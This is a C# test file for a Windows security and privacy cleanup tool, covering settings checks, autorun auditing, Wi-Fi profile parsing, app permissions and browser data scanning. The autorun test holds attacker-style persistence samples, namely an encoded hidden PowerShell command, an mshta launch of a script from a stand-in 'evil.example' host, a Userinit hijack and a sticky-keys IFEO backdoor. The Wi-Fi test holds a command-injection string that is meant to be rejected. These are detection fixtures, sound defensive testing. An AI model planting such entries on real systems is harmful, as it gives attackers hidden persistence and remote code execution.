using CleanAnalog.Core.FileSystem;
using CleanAnalog.Core.Models;
using CleanAnalog.Core.Permissions;
using CleanAnalog.Core.Privacy;
using CleanAnalog.Core.Safety;
using CleanAnalog.Core.Security;
using CleanAnalog.Core.Services;

namespace CleanAnalog.Core.Tests;

public class SecurityEvaluatorTests
{
    static readonly DateTimeOffset Now = new(2026, 12, 1, 12, 0, 0, TimeSpan.Zero);

    static SecurityFacts Good() => new()
    {
        DefenderServiceEnabled = true, DefenderAntivirusEnabled = true, DefenderRealTime = true, DefenderSignatureAgeDays = 1,
        Firewall = new Dictionary<string, bool?> { ["Domain"] = true, ["Private"] = true, ["Public"] = true },
        UacEnableLua = 1, UacConsentPromptBehaviorAdmin = 5, UacPromptOnSecureDesktop = 1,
        BitLockerProtection = 1, SmartScreenExplorer = "Warn", LastUpdateInstalled = Now.AddDays(-10), SecureBoot = 1, MemoryIntegrity = 1,
    };

    static SecurityCheck Get(IReadOnlyList<SecurityCheck> checks, string id) => Assert.Single(checks, c => c.Id == id);

    [Fact]
    public void AllOnWhenEverythingIsSetUp()
    {
        var checks = SecurityEvaluator.Evaluate(Good(), Now);
        Assert.Equal(8, checks.Count);
        Assert.All(checks, c => Assert.Equal(CheckStatus.On, c.Status));
        Assert.All(checks, c =>
        {
            Assert.False(string.IsNullOrWhiteSpace(c.Explanation));
            Assert.False(string.IsNullOrWhiteSpace(c.FixLabel));
            Assert.False(string.IsNullOrWhiteSpace(c.FixUri));
        });
    }

    [Fact]
    public void FlagsWhatIsOff()
    {
        var f = Good() with
        {
            DefenderRealTime = false,
            Firewall = new Dictionary<string, bool?> { ["Domain"] = true, ["Private"] = true, ["Public"] = false },
            UacEnableLua = 0,
            BitLockerProtection = 0,
            SmartScreenExplorer = "Off",
            LastUpdateInstalled = Now.AddDays(-90),
            SecureBoot = 0,
            MemoryIntegrity = 0,
        };
        var checks = SecurityEvaluator.Evaluate(f, Now);
        foreach (var id in new[] { "antivirus", "firewall", "uac", "bitlocker", "smartscreen", "updates", "secureboot", "hvci" })
            Assert.Equal(CheckStatus.Off, Get(checks, id).Status);
        Assert.Contains("public", Get(checks, "firewall").Summary);
    }

    [Fact]
    public void OldSignaturesCountAsOff()
    {
        var checks = SecurityEvaluator.Evaluate(Good() with { DefenderSignatureAgeDays = 12 }, Now);
        Assert.Equal(CheckStatus.Off, Get(checks, "antivirus").Status);
    }

    [Fact]
    public void ThirdPartyAntivirusIsFine()
    {
        var f = Good() with { DefenderAntivirusEnabled = false, DefenderRealTime = false, OtherAntivirus = [("Contoso AV", true)] };
        var av = Get(SecurityEvaluator.Evaluate(f, Now), "antivirus");
        Assert.Equal(CheckStatus.On, av.Status);
        Assert.Contains("Contoso AV", av.Summary);
    }

    [Fact]
    public void UnreadableFactsAreUnknown()
    {
        var checks = SecurityEvaluator.Evaluate(new SecurityFacts(), Now);
        foreach (var id in new[] { "antivirus", "firewall", "uac", "bitlocker", "updates", "secureboot" })
            Assert.Equal(CheckStatus.Unknown, Get(checks, id).Status);
        // A missing SmartScreen value means the Windows default (warn).
        Assert.Equal(CheckStatus.On, Get(checks, "smartscreen").Status);
    }
}

public class PersistenceAuditTests
{
    [Fact]
    public void FlagsOddPlacesScriptsAndHijacks()
    {
        using var m = new TempMachine();
        var env = m.Env;
        AutorunEntry Run(string name, string command, bool? exists = true, SignatureInfo? sig = null) => new()
        {
            Source = AutorunSource.RunKey, Name = name, Location = "HKCU\\Run", Command = command, Program = PersistenceAudit.ProgramOf(command), ProgramExists = exists, Signature = sig,
        };
        var signed = new SignatureInfo(true, true, "Vendor");
        var entries = PersistenceAudit.Evaluate(
        [
            Run("Good", "\"" + Path.Combine(env.ProgramFiles, "Vendor", "app.exe") + "\" /bg", sig: signed),
            Run("Temp", Path.Combine(env.Temp, "x.exe") + " -silent", sig: signed),
            Run("Downloads", "\"" + Path.Combine(env.Downloads, "tool.exe") + "\"", sig: signed),
            Run("Loose", Path.Combine(env.RoamingAppData, "svc.exe"), sig: signed),
            Run("Encoded", "powershell.exe -w hidden -enc SQBFAFgA"),
            Run("Mshta", "mshta.exe https://evil.example/x.hta"),
            Run("Missing", "\"" + Path.Combine(env.ProgramFiles, "Gone", "gone.exe") + "\"", exists: false),
            Run("Unsigned", "\"" + Path.Combine(env.ProgramFiles, "Indie", "indie.exe") + "\"", sig: new SignatureInfo(false, false, null)),
            new AutorunEntry { Source = AutorunSource.Winlogon, Name = "Shell", Location = "Winlogon", Command = "explorer.exe" },
            new AutorunEntry { Source = AutorunSource.Winlogon, Name = "Userinit", Location = "Winlogon", Command = @"C:\Windows\system32\userinit.exe,C:\evil.exe" },
            new AutorunEntry { Source = AutorunSource.ImageFileExecutionOptions, Name = "sethc.exe", Location = "IFEO", Command = "cmd.exe" },
        ], env);

        string? Concern(string name) => entries.Single(e => e.Name == name).Concern;
        Assert.Null(Concern("Good"));
        Assert.Null(Concern("Shell"));
        Assert.Contains("temp", Concern("Temp"));
        Assert.Contains("Downloads", Concern("Downloads"));
        Assert.Contains("loose", Concern("Loose"));
        Assert.Contains("PowerShell", Concern("Encoded"));
        Assert.Contains("web", Concern("Mshta"));
        Assert.Contains("missing", Concern("Missing"));
        Assert.Contains("signature", Concern("Unsigned"));
        Assert.NotNull(Concern("Userinit"));
        Assert.NotNull(Concern("sethc.exe"));
        // Entries with a concern come first.
        Assert.True(entries.TakeWhile(e => e.Concern != null).Count() == entries.Count(e => e.Concern != null));
    }

    [Theory]
    [InlineData("\"C:\\Program Files\\App\\app.exe\" --x", "C:\\Program Files\\App\\app.exe")]
    [InlineData("C:\\Program Files\\App\\app.exe --x", "C:\\Program Files\\App\\app.exe")]
    [InlineData("rundll32.exe shell32.dll,Control_RunDLL", "rundll32.exe")]
    [InlineData("C:\\tools\\run.bat now", "C:\\tools\\run.bat")]
    public void ProgramOf(string command, string program) => Assert.Equal(program, PersistenceAudit.ProgramOf(command));
}

public class WifiParserTests
{
    const string Profiles = """

        Profiles on interface Wi-Fi:

        Group policy profiles (read only)
        ---------------------------------
            Corp Net

        User profiles
        -------------
            All User Profile     : Home-5G
            All User Profile     : Cafe : Central
            All User Profile     : Home-5G
        """;

    [Fact]
    public void ParsesProfilesAndConnection()
    {
        var list = WifiParser.ParseProfiles(Profiles);
        Assert.Equal(["Home-5G", "Cafe : Central"], list.Select(p => p.Name));
        var connected = WifiParser.ParseConnected("    Name : Wi-Fi\r\n    SSID                   : Home-5G\r\n    BSSID                  : aa:bb:cc:dd:ee:ff\r\n");
        Assert.Equal(["Home-5G"], connected);
        var merged = WifiParser.Merge(list, connected);
        Assert.True(merged[0].Connected);
        Assert.Equal("Home-5G", merged[0].Name);
    }

    [Fact]
    public void NoneIsSkipped() =>
        Assert.Empty(WifiParser.ParseProfiles("User profiles\n-------------\n    <None>\n"));

    [Fact]
    public void ForgetCommandIsTheFixedNetshCommand()
    {
        var cmd = WifiParser.ForgetCommand("Hotel Guest");
        Assert.Equal("wlan-delete", cmd.Id);
        Assert.EndsWith("netsh.exe", cmd.FileName, StringComparison.OrdinalIgnoreCase);
        Assert.Contains("name=Hotel Guest", cmd.Args);
        Assert.ThrowsAny<ArgumentException>(() => WifiParser.ForgetCommand("x\" & del *"));
    }
}

public class ConsentStoreTests
{
    [Fact]
    public void BuildsEntriesAndSwitches()
    {
        long now = DateTimeOffset.Now.ToFileTime();
        var snap = ConsentStore.Build(
        [
            new ConsentKey("webcam", null, false, "Allow", null, null),
            new ConsentKey("webcam", null, true, "Deny", null, null),
            new ConsentKey("webcam", "C:#Program Files#Zoom#bin#Zoom.exe", true, "Allow", now, 0),
            new ConsentKey("webcam", "C:#Old#gone.exe", true, "Allow", now - 1000, now),
            new ConsentKey("microphone", "Microsoft.WindowsSoundRecorder_8wekyb3d8bbwe", false, "Deny", null, null),
            new ConsentKey("location", "Some.App_x", false, "Prompt", null, null),
        ], p => !p.Contains("Old"));

        Assert.Equal(4, snap.Entries.Count);
        var zoom = Assert.Single(snap.Entries, e => e.AppKey.Contains("Zoom"));
        Assert.True(zoom.Desktop);
        Assert.True(zoom.InUse);
        Assert.Equal(@"C:\Program Files\Zoom\bin\Zoom.exe", zoom.ExePath);
        Assert.Equal(ConsentDecision.Allowed, zoom.Decision);
        Assert.Equal("Camera", zoom.Capability.Title);
        Assert.True(Assert.Single(snap.Entries, e => e.AppKey.Contains("gone")).Missing);
        Assert.Equal(ConsentDecision.Denied, Assert.Single(snap.Entries, e => e.Capability.Id == "microphone").Decision);
        Assert.Equal(ConsentDecision.NotDecided, Assert.Single(snap.Entries, e => e.Capability.Id == "location").Decision);

        var sw = Assert.Single(snap.Switches);
        Assert.Equal(ConsentDecision.Allowed, sw.Global);
        Assert.Equal(ConsentDecision.Denied, sw.DesktopApps);
        Assert.All(ConsentStore.Capabilities, c => Assert.StartsWith("ms-settings:", c.SettingsUri));
    }
}

public class PrivacyScannerTests
{
    sealed class FakeDb : IBrowserDbReader { public long? Count(string dbPath, string sql) => 42; }
    sealed class FakeRegistry : IRecentRegistry
    {
        public int? Count(string subKey) => subKey.EndsWith("RunMRU") ? 5 : null;
        public string? Clear(string subKey, string backupFile) => null;
    }

    [Fact]
    public void RowsPerBrowserProfileAndRunningBrowsersAreProtected()
    {
        using var m = new TempMachine();
        var chrome = Path.Combine(m.Env.LocalAppData, "Google", "Chrome", "User Data", "Default");
        m.File(Path.Combine(chrome, "Cache", "Cache_Data", "data_1"), 9000);
        m.File(Path.Combine(chrome, "History"), 5000);
        m.File(Path.Combine(chrome, "Network", "Cookies"), 3000);
        m.File(Path.Combine(chrome, "Web Data"), 3000);
        var edge = Path.Combine(m.Env.LocalAppData, "Microsoft", "Edge", "User Data", "Default");
        m.File(Path.Combine(edge, "Cache", "Cache_Data", "data_1"), 9000);
        m.File(Path.Combine(m.Env.RoamingAppData, "Microsoft", "Windows", "Recent", "a.docx.lnk"), 500);

        var scanner = new PrivacyScanner(m.Env, new SafetyPolicy(m.Env), new StaticProcessNames("msedge.exe"), new DirectorySizer(new RoundedAllocatedSize()), new FakeDb(), new FakeRegistry());
        var plan = scanner.Scan();
        var items = plan.Result.Items;

        var cache = Assert.Single(items, i => i.CategoryId == "browser:chrome" && i.Name == "Cache");
        Assert.Equal(Risk.Safe, cache.Risk);
        Assert.True(cache.SelectedByDefault);
        var cookies = Assert.Single(items, i => i.CategoryId == "browser:chrome" && i.Name == "Cookies");
        Assert.Equal(Risk.Caution, cookies.Risk);
        Assert.False(cookies.SelectedByDefault);
        var autofill = Assert.Single(items, i => i.CategoryId == "browser:chrome" && i.Name.StartsWith("Autofill"));
        Assert.True(plan.DbEdits.ContainsKey(autofill.Id));

        var edgeCache = Assert.Single(items, i => i.CategoryId == "browser:edge");
        Assert.StartsWith("running:", edgeCache.Tag);
        Assert.False(edgeCache.SelectedByDefault);
        Assert.Contains("edge", plan.RunningBrowsers);

        var run = Assert.Single(items, i => i.Tag == PrivacyPlan.RegistryTag);
        Assert.True(plan.RegistryKeys.ContainsKey(run.Id));
        Assert.Single(items, i => i.CategoryId == "recent" && i.Name == "Recent files");

        // Every file part is inside the scope built for it.
        var policy = new SafetyPolicy(m.Env);
        var parts = plan.Parts.Values.SelectMany(p => p).ToList();
        var scope = PrivacyScanner.Scope(parts);
        Assert.All(parts, p => Assert.True(policy.Check(p.Path, scope).Allowed, p.Path));
    }
}
